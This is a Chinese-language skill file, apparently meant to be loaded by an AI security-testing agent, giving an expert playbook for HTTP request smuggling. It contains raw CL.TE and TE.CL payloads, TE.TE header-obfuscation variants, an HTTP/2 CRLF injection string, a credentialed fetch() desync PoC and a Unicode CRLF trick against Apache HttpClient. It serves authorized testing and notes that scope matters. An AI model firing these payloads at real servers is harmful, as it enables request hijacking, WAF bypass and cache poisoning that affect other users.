---
name: request-smuggling
description: >-
  请求走私——代理/CDN/负载均衡与源站报文边界（CL vs TE）、HTTP/2→HTTP/1 转换不一致或 fetch 管线客户端 desync 时用。
category: web
layer: technique
tags: [technique, web, request, smuggling]
---

# 技能：HTTP 请求走私 — 专家攻击剧本

> **AI 加载指令**：专家级 HTTP 失步（desync）技术。涵盖 CL.TE、TE.CL、TE.TE 混淆变体、HTTP/2 降级与伪头混淆、客户端失步（浏览器 `fetch` 管道）、工具辅助 fuzz。假定熟悉原始 HTTP/1.1 分帧和反向代理拓扑。这并非"头注入"——而是各跳（hop）之间**消息边界判断不一致**。

## 0. 相关路由
[ghost-bits-cast-attack](../ghost-bits-cast-attack/SKILL.md) 当 HTTP 客户端为 **Apache HttpClient <= 4.5.9**（HTTPCLIENT-1974/1978）时——向头值注入 `瘍瘊`（U+760D U+760A，低字节 `\r\n`）使底层字符到字节写入器输出字面量 CRLF，在源站拆分请求，不依赖 CL/TE 不一致；[crlf-injection](../crlf-injection/SKILL.md) —— 响应头拆分/头值注入属另一面，本技能只处理请求分帧不一致，两者不要混用判据。

## 1. 核心概念与首次探测
定义：两个以上 HTTP 处理实体对**同一 TCP/TLS 流**中第一个请求在哪里结束、第二个请求从哪里开始存在分歧，使攻击者在一个逻辑请求中夹带部分或完整第二个请求。

```
  客户端          前端（代理/WAF）              后端（源站）
     |                     |                            |
     |==== 请求 A+B ====>|                            |
     |                     | 解析边界 #1                | 解析边界 #2
     |                     |         \                  |         /
     |                     |          不同的切分点
     |                     |                            |
     v                     v                            v
                   请求 A（可见）                 请求 A' + 走私的 B
```
前端解析边界 #1 与后端 #2 切分点不同→前端见请求 A，后端见 A'+走私的 B。与 CRLF 注入区别：CRLF 注入**响应/头行**；走私针对 RFC 7230 消息分帧（`Content-Length`/`chunked`）实现差异。高价值影响：绕过 WAF（走私 body 在前端不可见）、共享源站连接上劫持其他用户请求（队列投毒）、辅助缓存投毒、认证边界混淆。仅在**授权范围**内测试；并发走私会污染连接池、破坏缓存、影响其他租户，优先隔离环境/低流量时段。

路由说明：当你怀疑 CDN/反向代理与源站在请求结束边界上判断不一致，或在 H2 到 H1 降级过程中出现异常拼接时，加载本技能。

**CL.TE 首次探测（前端信任 CL，后端信任分块）**

假设：前端优先处理 `Content-Length`，后端优先处理 `Transfer-Encoding: chunked`。使用非常短的 CL，使前端接受一个假的结束，而后端继续分块解析，把剩余字节留给下一个请求：
```http
POST / HTTP/1.1
Host: target.example
Content-Type: application/x-www-form-urlencoded
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```
前端按 `Content-Length: 13` 只读 13 字节（`0\r\n\r\nSMUGGLED`）认为请求完成；后端按分块解析，`0` 结束块后 **`SMUGGLED` 及之后内容**视为**下一请求起始字节流**。若目标对重复头/大小写/空格敏感，微调 TE 变体（见§2）匹配"前端忽略 TE、后端执行 TE"。

**TE.CL 首次探测（前端信任分块，后端信任 CL）**

假设：前端解析分块，后端只读取 `Content-Length`。将 CL 设为分块长度行的字节数（通常为 `4`：两个十六进制字符 + `\r\n`），这样后端只消费长度行，把剩余内容留在缓冲区中供后续请求拼接。在分块中嵌入第二个请求（所有行结尾均为 **CRLF**；`35` 十六进制分块长度 = 53 字节）：
```http
POST / HTTP/1.1
Host: target.example
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

35
GET /admin HTTP/1.1
Host: target.example
Foo: x

0


```
后端（CL）从 body 开头只读 4 字节 `3 5 \r \n`→标记 body 完成，剩余字节留在 TCP 读缓冲区；前端（TE）按完整流分块解析。修改路径/头要重算分块长度。更长走私（如 `POST`+`Content-Length: 11`+`x=1`）分块长度约 `0x76`=118 字节；`Content-Length: 4` 仍可将后端钉在只读长度行。实践要点：分块长度必须有效十六进制；第二个请求须满足目标 Host/路径/会话 cookie 预期；时序窗口和连接复用决定能否命中其他用户请求。

## 2. TE.TE 漏洞
前后端都声称处理 `Transfer-Encoding`，但对哪个 TE 值有效/一致存在分歧→一侧看到分块另一侧没有。8 种混淆变体探测解析器差异（`\t`=真实 TAB）：
```http
Transfer-Encoding: xchunked
```
```http
Transfer-Encoding : chunked
```
```http
Transfer-Encoding: chunked
Transfer-Encoding: chunked
```
```http
Transfer-Encoding: x
```
```http
Transfer-Encoding:[TAB]chunked
```
（`[TAB]` 换真实 `\x09`。）
```http
 Transfer-Encoding: chunked
```
（行首前导空格。）
```http
X: X
Transfer-Encoding: chunked
```
（上一行值 `X`，下一行以 `Transfer-Encoding` 开头：利用**行续接/宽松头解析**，某一跳可能错误合并或拆分行；分隔符可能 `\n` 或 `\r\n`，取决于技术栈。）
```http
Transfer-Encoding
: chunked
```
（字段名与冒号在**不同物理行**；某些解析器仍视为有效 `Transfer-Encoding: chunked`。）
策略：对每一对（前端、后端）枚举哪侧将每个变体接受为 `chunked`，然后用 §1 的 CL.TE/TE.CL 映射。

## 3. HTTP/2 请求走私
H2→H1 降级：边缘支持 H2、源站 H1.1；未严格规范化头和 body 边界时可见：伪头到常规头映射顺序不正确；被禁头（如某些 `Connection` 组合）被错误转发；重复头合并规则与源站不一致。
伪头/头注入走私概念 payload（下游 H1 解析器将某些字节视为新请求开始）：
```text
header ignored\r\n\r\nGET / HTTP/1.1\r\nHost: target
```
若某一跳将完整字符串保留在头值中，下一跳在 H1 重建时错误拆分，解析可能在 `\r\n\r\n` 处开始新的 `GET / HTTP/1.1`。测试方向：H2 中 `Transfer-Encoding`/`Content-Length` 重复与大小写处理（H2 要求小写，转换层可能出问题）；`:method`/`:path` 含异常字符时的降级行为；隧道或扩展 CONNECT 与走私的相互作用。

## 4. 客户端失步
浏览器对请求体处理与中间件/源站不同，或 `no-cors`+预检豁免允许产生类似经典 CL.TE/TE.CL 队列效应的异常消息。HEAD+GET 链：某些技术栈历史上错误处理 HEAD 响应体、后续流水化或连接复用，须结合具体浏览器版本和代理行为验证。
JavaScript PoC（body 设为包含 `GET` 的原始字节，no-cors+凭据）：
```javascript
fetch("https://target.example/vulnerable", {
  method: "POST",
  mode: "no-cors",
  credentials: "include",
  body: "GET /admin HTTP/1.1\r\nHost: target.example\r\n\r\n"
});
```
浏览器安全模型限制直接读取；成功往往表现为同连接上其他请求的副作用或服务器日志/行为异常，而非直接读响应。结合 SOP、CORS、扩展/代理因素评估。

## 5. 工具
Burp Suite — HTTP Request Smuggler（BApp Store，自动失步检测/常见变体/时序差）；defparam/smuggler（GitHub，批量生成发送走私探测的 Python 脚本）；dhmosfunk/simple-http-smuggler-generator（GitHub，快速组装原始 CL.TE/TE.CL 模板）。先被动确认前端+源站两跳路径，选破坏性最小的探测，生产环境降低并发。

## 6. 检测判据（原决策树改紧凑）
路径中有反向代理/CDN？否→经典走私可能性低（仍需测 H2 失步）；是→能否同时发送 TE 和 CL？否→测仅限 H2 的问题（伪头、reset）；是→前端更倾向哪一个？CL 胜出→CL.TE 探测（§1）；TE 胜出→TE.CL 探测（§1）；错误/连接问题→TE.TE 混淆（§2）。随后看时序/内容/队列投毒信号，调整分块大小+CL 对齐，成对矩阵测哪一跳接受哪个变体，最后用第二个走私请求确认（可安全重放）或 Collaborator 式旁路信号。

## 7. 高级参考
按需加载 [H2_SMUGGLING_VARIANTS.md](./H2_SMUGGLING_VARIANTS.md)：带字节级 payload 的 H2.CL/H2.TE 变体；CL.0（连接关闭失步）技术与检测；Fat GET 请求走私（GET 带 body）；请求走私→缓存投毒链（响应队列错位）；通过浏览器 Fetch API 的客户端失步（CSD）含 JS PoC 模板；CDN/反向代理产品行为矩阵（HAProxy、Nginx、Apache、Cloudflare、AWS ALB、Envoy、Varnish）。

## 8. 相关路由
输入进入解释器/查询语言/模板（而非 HTTP 分帧）→[sqli-sql-injection](../sqli-sql-injection/SKILL.md)/[ssti-server-side-template-injection](../ssti-server-side-template-injection/SKILL.md)/[xss-cross-site-scripting](../xss-cross-site-scripting/SKILL.md)；响应头拆分/Location CRLF→[CRLF Injection](../crlf-injection/SKILL.md)；缓存与路径键混淆→[Web Cache Deception](../web-cache-deception/SKILL.md)。一旦确认是 **HTTP 消息边界**问题而非参数注入，就停留在本技能内，避免错误路由到通用注入工作流。
